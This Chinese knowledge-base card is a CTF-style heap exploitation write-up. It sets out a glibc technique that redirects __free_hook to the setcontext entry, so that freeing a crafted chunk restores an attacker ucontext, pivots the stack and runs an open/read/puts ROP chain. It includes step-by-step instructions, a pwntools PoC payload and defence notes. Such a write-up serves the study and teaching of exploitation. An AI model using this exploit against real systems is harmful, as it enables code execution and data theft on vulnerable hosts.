---
id: binary-pwn-heap-house-of-yiqidangqian-setcontext-entry-orw
title: House of 一骑当千：free_hook 直呼 setcontext 入口，借 ABI 的 rdi 参数恢复 ucontext 完成栈迁移 ORW
type: scenario
domain: binary
path: binary/pwn/heap
technique: house-of-yiqidangqian-direct-setcontext-entry-pivot
tags:
- pwn
- heap
- glibc
- free-hook
- setcontext
- ucontext
- stack-pivot
- rop
- orw
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1156
  verified_at: '2026-12-13T12:44:06+08:00'
  notes: 已对照原文全文及8张图片核对：free+170跳setcontext入口、push rdi/lea rsi/pop rdx序言、rdx+0xe0的fpstate可写指针与rdx+0x1c0的ssp、SigreturnFrame参数、open/read/puts回显flag均一致；与bridge卡机制不同理由成立；已把原文未声明的glibc 2.31措辞改为原文环境2.29+
url: /docs/binary/pwn/heap/binary-pwn-heap-house-of-yiqidangqian-setcontext-entry-orw/
draft: false
kb_aliases:
- House of 一骑当千
- 直接调用 setcontext
- setcontext 函数入口
- push rdi pop rdx
- ucontext 栈迁移
- free_hook setcontext 入口
- fpstate 0xe0 可写指针
---

# 一句话结论

不依赖 `setcontext+53/+61` 的寄存器约定、也不需要 rdi→rdx 的 bridge gadget：直接把 `__free_hook` 指向 `setcontext` 函数**入口**。`free(ptr)` 时 `rdi = ptr`（攻击者可控的堆块），setcontext 序言 `push rdi`、做完 `rt_sigprocmask` 后 `pop rdx`，把 rdx 设成攻击者布置的 `ucontext_t`；随后它按 `uc_mcontext` 恢复 rsp/rip 等寄存器完成栈迁移。只要在 `ucontext+0xe0` 放一个可读写指针给 `fpregs`（`fldenv` 用）、`+0x1c0` 的 `__ssp` 与 `uc_sigmask` 可为零，就能把 free 调用直接变成 ORW ROP。

# 原理

- **参数 ABI 的稳定性**：`int setcontext(const ucontext_t *ucp)` 按 SysV x86-64 ABI，第一个参数恒在 `rdi`。glibc 2.29 起 `setcontext+61` 之类的片段改成从 `rdx` 取 ucontext，逼得利用者去找 bridge gadget；而调用函数**入口**时，函数自己的序言会处理这个参数——原文环境（保留 `__free_hook` 的 2.29+ 版本）反汇编为 `push rdi; lea rsi,[rdi+0x128]; xor edx,edx; mov edi,2; mov r10d,8; syscall`（rt_sigprocmask），随后 `pop rdx`，于是 `rdx = ucp`。这就是"一骑当千"的核心：用函数入口而非中段 gadget，未来即使内部改用 rcx/r15，入口的 rdi 约定仍然成立。
- **free 路径**：`__libc_free` 读取 `__free_hook`，非空则 `hook(mem, RETURN_ADDRESS(0))`；当时 `rdi = mem`，即被 free 堆块的用户指针，内容完全由攻击者布置。
- **ucontext 关键字段**：setcontext 只操作 `uc_mcontext`（gregs 恢复 r8–r15/rdi/rsi/rbp/rbx/rdx/rax/rcx/rsp/rip 等）、`uc_sigmask`、`__fpregs_mem`、`__ssp`。恢复 rsp/rip 即完成栈迁移与首次跳转；`uc_sigmask` 经测试全 0 可用。
- **必须可写的 fpregs**：除寄存器外，setcontext 执行 `mov rcx, [rdx+0xe0]; fldenv [rcx]`，所以 `ucontext+0xe0` 必须放一个**可读写**地址（如 libc 数据段某处），否则在栈迁移前崩溃；`+0x1c0` 的 `__ssp` 用于 `ldmxcsr`，测试填 0 也能平稳通过。
- **首跳与后续 ROP 的衔接**：把 `frame.rsp` 设为 `free_hook + 8`、`frame.rip` 设为 `open`，free 触发后先执行 `open("./flag")`，open 返回时 `ret` 正好落到 free_hook+8 处布置的 `pop rdi; ret` 开始的 ROP 链，继续 `read(3, buf, 0x100)`、`puts(buf)` 输出 flag。
- **与 setcontext+61 的差异**：不需要 bridge gadget/rdx 控制、不需要 `[fake_ctx+0x20]` 之类的二段跳；代价是 ucontext 必须满足 fpstate 指针可写、`__ssp`/sigmask 可用等额外字段约束。

# 触发条件

- glibc 保留可写 `__free_hook`（2.33 及以下，或对应分支），或存在其它"调用时 rdi 指向攻击者可控内存"的可劫持函数指针。
- 已泄露 libc 基址，具备任意分配/写或 tcache poisoning 能覆盖 `__free_hook`。
- 能控制被 free 的 chunk 内容，用于放 SigreturnFrame/ucontext；能找到一个可读写地址填 `+0xe0` 的 fpstate 指针。
- free 路径以 `rdi = chunk` 调用 hook（标准 `__libc_free` 满足）。

# 利用步骤

1. 泄露 libc（如 unsorted bin），解析 `__free_hook`、`setcontext`、`open/read/puts`、`pop rdi/rsi/rdx; ret` 等地址。
2. 通过任意分配把 `__free_hook` 改写为 `setcontext`（函数入口，不加偏移）；在其后连续布置 ROP：`pop rdi; buf; pop rsi; 0; pop rdx; 0x100; read; pop rdi; buf; puts`，并在 `free_hook+0x100` 放 `"./flag"`。
3. 用 pwntools `SigreturnFrame` 构造 ucontext：`rsp = free_hook+8`、`rip = open`、`rdi = buf`、`rsi = 0`，并设置 `frame['&fpstate'] = <可读写地址>`（原文用 libc 数据段 `libc+0x3b8000+0x1000`，实际按 vmmap 选择）。
4. 把 frame 写进另一个受控堆块，`free` 它触发：free → setcontext 入口 → `pop rdx` 得 ucontext → 恢复寄存器 → `open` → 返回落到 free_hook+8 的 ROP → `read` 读 flag 到 buf → `puts` 输出。
5. gdb 在 `setcontext`、`setcontext+37`（`fldenv`）、`open` 下断确认 rdx=fp、[rdx+0xe0] 可读，再取真实 flag。

# PoC

```python
buf_addr = libc.sym['__free_hook'] + 0x100
frame = SigreturnFrame()
frame.rsp = libc.sym['__free_hook'] + 8
frame.rip = libc.sym['open']
frame.rdi = buf_addr
frame.rsi = 0
frame['&fpstate'] = libc.address + 0x3b8000 + 0x1000   # 任选可读写区域，按目标 vmmap 调整
frame = bytes(frame)

payload  = p64(libc.sym['setcontext'])      # free_hook 指向函数入口
payload += p64(pop_rdi) + p64(3)
payload += p64(pop_rsi) + p64(buf_addr)
payload += p64(pop_rdx) + p64(0x100)
payload += p64(libc.sym['read'])
payload += p64(pop_rdi) + p64(buf_addr)
payload += p64(libc.sym['puts'])
payload  = payload.ljust(0x100, b'\x00')
payload += b'./flag\x00'

edit(0, payload)   # 写到 free_hook 所在块
edit(1, frame)     # 另一个块放 ucontext
free(1)            # rdi=frame块 -> setcontext入口 -> 栈迁移 -> ORW
```

# 变体与关联

- 对照卡：[[binary-pwn-heap-freehook-setcontext61-bridge-orw]]（`setcontext+61` 需要 rdx，先用 bridge gadget 把 rdi 转成 rdx）；本卡直呼入口，不需要 bridge，对 setcontext 内部寄存器约定变化更鲁棒。
- 同类入口替代：[[binary-pwn-heap-freehook-svcudp-reply-leave-ret-stack-pivot-orw]]（svcudp_reply+22 三级解引用栈迁移，不需要 ucontext/fpstate 约束）。
- 变体：`frame.rsp` 可直接指向完整 ROP 链而不用 `open` 首跳；`rip` 可设 `setcontext` 后接的任意 gadget；fpstate 指针可指向堆上清零区，但必须是可读写映射。
- 边界：glibc 2.34+ 移除 `__free_hook` 后该入口失效（可迁移到其他以 rdi 传参的可劫持函数指针）；CET/shadow stack 会阻断 ROP；ucontext 布局随 glibc 版本微调，必须按目标 libc 核对偏移。

# 检测与防御

- 检测：`__free_hook` 被写成 libc `setcontext` 入口附近、堆上出现完整 ucontext（rsp/rip 指向 libc gadget/函数、+0xe0 指向数据段）、free 后紧跟 open/read/write 序列。
- 防御：升级到移除 hook 的 glibc（2.34+）；修复 UAF/任意分配；启用 CET/shadow stack 阻断 ROP 栈迁移。
- 加固：对敏感文件 open 做审计与 seccomp 限制；监控 `__free_hook` 等函数指针区域完整性。
